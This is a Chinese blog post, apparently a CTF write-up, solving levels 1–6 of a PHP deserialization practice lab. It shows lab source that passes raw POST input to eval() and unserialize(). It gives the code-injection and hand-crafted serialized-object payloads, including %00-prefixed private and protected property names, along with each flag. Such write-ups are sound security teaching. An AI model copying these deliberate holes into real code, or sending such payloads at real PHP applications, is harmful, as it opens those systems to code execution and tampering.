---
title: 'PHPSerialize-labs 靶场 level 1–6：从实例化到权限修饰符'
date: 2026-11-26
category: ctf
tags: ['php', '反序列化', 'ctf', 'phpserialize-labs']
summary: 'HelloCTF PHPSerialize-labs 前六关通关记录：类实例化、属性传递、访问权限，到序列化六种类型和 protected/private 的 %00 前缀'
---

> PHPSerialize-labs 是 HelloCTF 的 PHP 反序列化入门靶场，每关给一段源码，考点从「怎么让对象说话」一路推到「怎么让序列化串骗过权限检查」
>
> 这篇按关记：源码考什么、payload 怎么写、为什么这么写，flag 都留着方便回头对照

## Level 1：类的实例化

```php
<?php 

class FLAG{
    public $flag_string = "HelloCTF{????}";

    function __construct(){
        echo $this->flag_string;
    }
}

$code = $_POST['code'];

eval($code);
```

`__construct` 是构造函数，`new` 一个对象时自动触发

> 触发条件：使用关键字 new 实例化对象时会自动调用构造方法

所以这关根本不用碰反序列化，把对象建出来它自己就把 `$flag_string` 打印了

payload

```http
code=new FLAG();
```

flag

```text
HelloCTF{OK_Now_y0u_c4n_se3_me}
```

## Level 2：对象中值的传递

```php
<?php

error_reporting(0);

 $flag_string = "HelloCTF{？？？？}";
 
 class FLAG{
        public $free_flag = "???";

        function get_free_flag(){
            echo $this->free_flag;
        }
    }
$target = new FLAG();

$code = $_POST['code'];

if(isset($code)){
       eval($code);
       $target->get_free_flag();
}
else{
    highlight_file('source');
}
```

`free_flag` 初始是 `"???"`，想要的是全局变量 `$flag_string` 的值

`eval` 和 `$flag_string` 在同一个作用域里，把值赋给 `$target->free_flag`，eval 之后紧接着调用的 `get_free_flag()` 就会打印出来

payload

```http
code=$target->free_flag=$flag_string;
```

flag

```text
Now Flag is HelloCTF{I_giv3_t0_y0u&y0u_giv3_t0_me}
```

## Level 3：对象中值的权限

```php
<?php

class FLAG{
    public $public_flag = "HelloCTF{?";
    protected $protected_flag = "?";
    private $private_flag = "?}";

    function get_protected_flag(){
        return $this->protected_flag;
    }

    function get_private_flag(){
        return $this->private_flag;
    }
}

class SubFLAG extends FLAG{
    function show_protected_flag(){
        return $this->protected_flag;
    }

    function show_private_flag(){
        return $this->private_flag;
    }
}

$target = new FLAG();
$sub_target = new SubFLAG();


$code = $_POST['code'];

if(isset($code)){
    eval($code);
} else {
    highlight_file(__FILE__);
    echo "Trying to get FLAG...<br>";
    echo "Public Flag: ".$target->public_flag."<br>";
    echo "Protected Flag:".$target->protected_flag ."<br>";
    echo "Private Flag:".$target->private_flag ."<br>";
}

?>
```

这关没给输出点，只给了一个可以直接执行代码的 `eval`，所以真正要搞清的是「谁能看见谁」

| | public | protected | private |
| --- | --- | --- | --- |
| FLAG 类内部 | √ | √ | √ |
| SubFLAG 子类内部 | √ | √ | 继承不到（null） |
| 类外部 | √ | error | error |
| 读取方式 | `$target->public_flag` | `$target->get_protected_flag()` | `$target->get_private_flag()` |

protected 和 private 在类外部直接读都是 error，但类自己的 public 方法在内部读得到，所以借 getter 把它们捞出来就行

payload

```http
code=echo $target->public_flag . $target->get_protected_flag() . $target->get_private_flag();
```

flag

```text
HelloCTF{se3_me_4nd_g3t_mmmme}
```

## Level 4：序列化初体验

```php
<?php

class FLAG3{
    private $flag3_object_array = array("se3","me");
}

class FLAG{
     private $flag1_string = "ser4l1ze";
     private $flag2_number = 2;
     private $flag3_object;

    function __construct() {
        $this->flag3_object = new FLAG3();
    }
}

$flag_is_here = new FLAG();


$code = $_POST['code'];

if(isset($code)){
    eval($code);
} else {
    highlight_file(__FILE__);
}
```

和第三关最大的差别是没有输出点，也没有 getter

- `$flag1_string` 和 `$flag2_number` 在代码里从来没被任何方法读取过，`__construct` 只给 `flag3_object` 赋值，所以「触发输出」这条路走不通
- 但是 `serialize()` 导出的是对象的完整状态，跟属性有没有被用过无关，两个私有属性照样会完整出现在序列化串里
- 考点因此从「控制代码流」变成了「读取对象状态」—— 没有 echo，就让 `serialize()` 自己当那个 echo

payload

```http
code=echo serialize($flag_is_here);
```

flag（这关的 flag 直接回显在页面里了）

```text
ser4l1ze2se3me
```

## Level 5：序列化的普通值规则

```php
 <?php

class a_class{
    public $a_value = "HelloCTF";
}
$a_object = new a_class();
$a_array = array(a=>"Hello",b=>"CTF");
$a_string = "HelloCTF";
$a_number = 678470;
$a_boolean = true;
$a_null = null;

?>

<?php

$your_object = unserialize($_POST['o']);
$your_array = unserialize($_POST['a']);
$your_string = unserialize($_POST['s']);
$your_number = unserialize($_POST['i']);
$your_boolean = unserialize($_POST['b']);
$your_NULL = unserialize($_POST['n']);

if(
    $your_boolean && 
    $your_NULL == null &&
    $your_string == "IWANT" &&
    $your_number == 1 &&
    $your_object->a_value == "FLAG" &&
    $your_array['a'] == "Plz" && $your_array['b'] == "Give_M3"
){
    echo $flag;
}
else{
    echo "You really know how to serialize?";
}

```

靶场很贴心地先给了一份示范，把每种类型的真实序列化串打出来让你照抄格式

```text
See How to serialize:
a_object: O:7:"a_class":1:{s:7:"a_value";s:8:"HelloCTF";}
a_array: a:2:{s:1:"a";s:5:"Hello";s:1:"b";s:3:"CTF";}
a_string: s:8:"HelloCTF";
a_number: i:678470;
a_boolean: b:1;
a_null: N;
Now your turn!
```

六个参数各自对照

| 目标 | 参数 | 要求 | 该填的序列化串 |
| --- | --- | --- | --- |
| `$your_object->a_value` | `o` | == `"FLAG"` | `O:7:"a_class":1:{s:7:"a_value";s:4:"FLAG";}` |
| `$your_array['a']`、`['b']` | `a` | == `"Plz"`、`"Give_M3"` | `a:2:{s:1:"a";s:3:"Plz";s:1:"b";s:7:"Give_M3";}` |
| `$your_string` | `s` | == `"IWANT"` | `s:5:"IWANT";` |
| `$your_number` | `i` | == `1` | `i:1;` |
| `$your_boolean` | `b` | 真值 | `b:1;` |
| `$your_NULL` | `n` | == `null` | `N;` |

`s:5:"IWANT"` 里的 `5` 必须和字符串实际长度一致，整个串一个字符都不能错，否则 `unserialize` 直接返回 false

payload

```http
o=O:7:"a_class":1:{s:7:"a_value";s:4:"FLAG";}&s=s:5:"IWANT";&a=a:2:{s:1:"a";s:3:"Plz";s:1:"b";s:7:"Give_M3";}&i=i:1;&b=b:1;&n=N;
```

flag

```text
HelloCTF{Gre4t,y0u_can_als0_ser4l1ze2se_1n_y0ur_m1nd!}
```

## Level 6：序列化的权限修饰规则

```php
 <?php

class protectedKEY{
    protected $protected_key;

    function get_key(){
        return $this->protected_key;
    }
}

class privateKEY{
    private $private_key;

    function get_key(){
        return $this->private_key;
    }

}

?>

<?php

$protected_key = unserialize($_POST['protected_key']);
$private_key = unserialize($_POST['private_key']);

if(isset($protected_key)&&isset($private_key)){
    if($protected_key->get_key() == "protected_key" && $private_key->get_key() == "private_key"){
        echo $flag;
    } else {
        echo "We Call it %00_Contr0l_Characters_NULL!";
    }
} else {
    highlight_file(__FILE__);
}
```

这一关把前一关的「拼字符串」和第三关的「权限」缝在了一起 —— 属性是 protected / private 的，序列化串里它们的名字前面会多出不可见的控制字符

靶场先给了一份 URL 编码过的示范，因为那些 NUL 字节没法直接打出来

```text
See Carfully~
protected's serialize: O%3A12%3A%22protectedKEY%22%3A1%3A%7Bs%3A16%3A%22%00%2A%00protected_key%22%3BN%3B%7D
private's serialize: O%3A10%3A%22privateKEY%22%3A1%3A%7Bs%3A23%3A%22%00privateKEY%00private_key%22%3BN%3B%7D
```

urldecode 回来，`%00` 变成真正的 `\0`，结构就清楚了

```text
O:12:"protectedKEY":1:{s:16:"\0*\0protected_key";N;}
O:10:"privateKEY":1:{s:23:"\0privateKEY\0private_key";N;}
```

两种修饰符的前缀格式不一样

| 修饰符 | 属性名前缀 | 长度怎么算 |
| --- | --- | --- |
| public | 什么都没有 | 名字本身的长度 |
| protected | `\0*\0` | `\0*\0`(3) + `protected_key`(13) = 16 |
| private | `\0类名\0` | `\0`(1) + `privateKEY`(10) + `\0`(1) + `private_key`(11) = 23 |

把 `N`（null）换成真正的值，长度字段跟着改

```text
O:12:"protectedKEY":1:{s:16:"\0*\0protected_key";s:13:"protected_key";}
O:10:"privateKEY":1:{s:23:"\0privateKEY\0private_key";s:11:"private_key";}
```

发出去的时候还得变回 URL 编码，`%00` 不能被浏览器或代理当成普通字符处理

payload

```http
protected_key=O%3A12%3A%22protectedKEY%22%3A1%3A%7Bs%3A16%3A%22%00%2A%00protected_key%22%3Bs%3A13%3A%22protected_key%22%3B%7D&private_key=O%3A10%3A%22privateKEY%22%3A1%3A%7Bs%3A23%3A%22%00privateKEY%00private_key%22%3Bs%3A11%3A%22private_key%22%3B%7D
```

flag

```text
HelloCTF{P3rm1ssi0n_Modif_1s_1mp0rtant}
```

## 这六关连起来看

- 前三关跟反序列化没关系，考的是「PHP 对象里有什么、谁看得见」—— 能 new、能改属性、能调方法就够了
- 第四关换思路：没有输出点的时候，`serialize()` 本身就是输出点，对象状态会整份导出来，跟属性有没有被读过无关
- 第五关开始手动拼串：`O` / `a` / `s` / `i` / `b` / `N` 六种类型，长度字段必须和内容严格对上，差一个字符就 unserialize 失败
- 第六关的 `%00` 不是编码怪癖，是 PHP 用来标记 protected（`\0*\0`）和 private（`\0类名\0`）的分隔符，写进 URL 必须转义成 `%00`
- 下次遇到「flag 在属性里但没有输出点」，先找 `serialize` / `var_dump` / `print_r`，再考虑魔术方法
